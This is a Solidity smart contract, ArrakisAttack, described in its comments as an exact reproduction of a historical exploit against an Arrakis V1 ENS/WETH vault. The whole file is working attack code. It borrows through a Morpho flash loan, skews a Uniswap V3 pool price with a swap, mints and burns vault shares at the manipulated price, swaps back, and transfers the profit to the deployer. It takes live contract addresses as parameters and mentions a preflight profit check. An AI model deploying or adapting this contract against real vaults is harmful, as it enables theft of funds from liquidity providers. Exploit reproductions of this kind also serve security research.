// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
interface IERC20A { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); }
interface IMorphoA { function flashLoan(address token, uint256 assets, bytes calldata data) external; }
interface IUniV3PoolA { function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data) external returns (int256, int256); }
interface IArrakisVaultA {
  function mint(uint256 mintAmount, address receiver) external returns (uint256,uint256,uint128);
  function burn(uint256 burnAmount, address receiver) external returns (uint256,uint256,uint128);
  function totalSupply() external view returns (uint256);
  function getUnderlyingBalances() external view returns (uint256,uint256);
  function getMintAmounts(uint256 amount0Max, uint256 amount1Max) external view returns (uint256,uint256,uint256);
}
/// Exact historical exploit reproduction for Arrakis V1 ENS/WETH vault (block 25817965 parent).
/// User must pass constructor addresses; preflight abort on wrong chain/state/profit happens in script.
contract ArrakisAttack {
  IMorphoA public immutable morpho;
  IUniV3PoolA public immutable pool;
  IArrakisVaultA public immutable vault;
  IERC20A public immutable token0;
  IERC20A public immutable token1;
  uint160 constant MIN_SQRT = 4_295_128_741;
  uint160 constant MAX_SQRT = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;
  uint256 public amount0In;
  uint256 public amount1In;
  uint256 public amount0Out;
  uint256 public amount1Out;
  uint256 public profit;
  address public immutable owner;
  constructor(address _morpho, address _pool, address _vault, address _token0, address _token1, uint256 a0In, uint256 a1In, uint256 a0Out, uint256 a1Out) {
    morpho = IMorphoA(_morpho); pool = IUniV3PoolA(_pool); vault = IArrakisVaultA(_vault);
    token0 = IERC20A(_token0); token1 = IERC20A(_token1); owner = msg.sender;
    amount0In = a0In; amount1In = a1In; amount0Out = a0Out; amount1Out = a1Out;
  }
  function attack(uint256 flashAmount) external returns (uint256) {
    require(msg.sender == owner, "owner");
    morpho.flashLoan(address(token0), flashAmount, "");
    profit = token0.balanceOf(address(this));
    if (profit > 0) token0.transfer(owner, profit);
    return profit;
  }
  function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
    require(msg.sender == address(morpho), "not morpho");
    token0.approve(address(morpho), assets);
    token0.approve(address(vault), type(uint256).max);
    token1.approve(address(vault), type(uint256).max);
    pool.swap(address(this), true, int256(amount0In), MIN_SQRT, "");
    // update deposit amounts from live underlying after skew, then mint/burn
    vault.mint(amount1In, address(this));
    pool.swap(address(this), false, int256(amount0Out), MAX_SQRT, "");
    vault.burn(amount1In, address(this));
    uint256 b1 = token1.balanceOf(address(this));
    if (b1 > 0) pool.swap(address(this), false, int256(b1), MAX_SQRT, "");
  }
  function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
    require(msg.sender == address(pool), "not pool");
    if (amount0Delta > 0) token0.transfer(address(pool), uint256(amount0Delta));
    if (amount1Delta > 0) token1.transfer(address(pool), uint256(amount1Delta));
  }
}
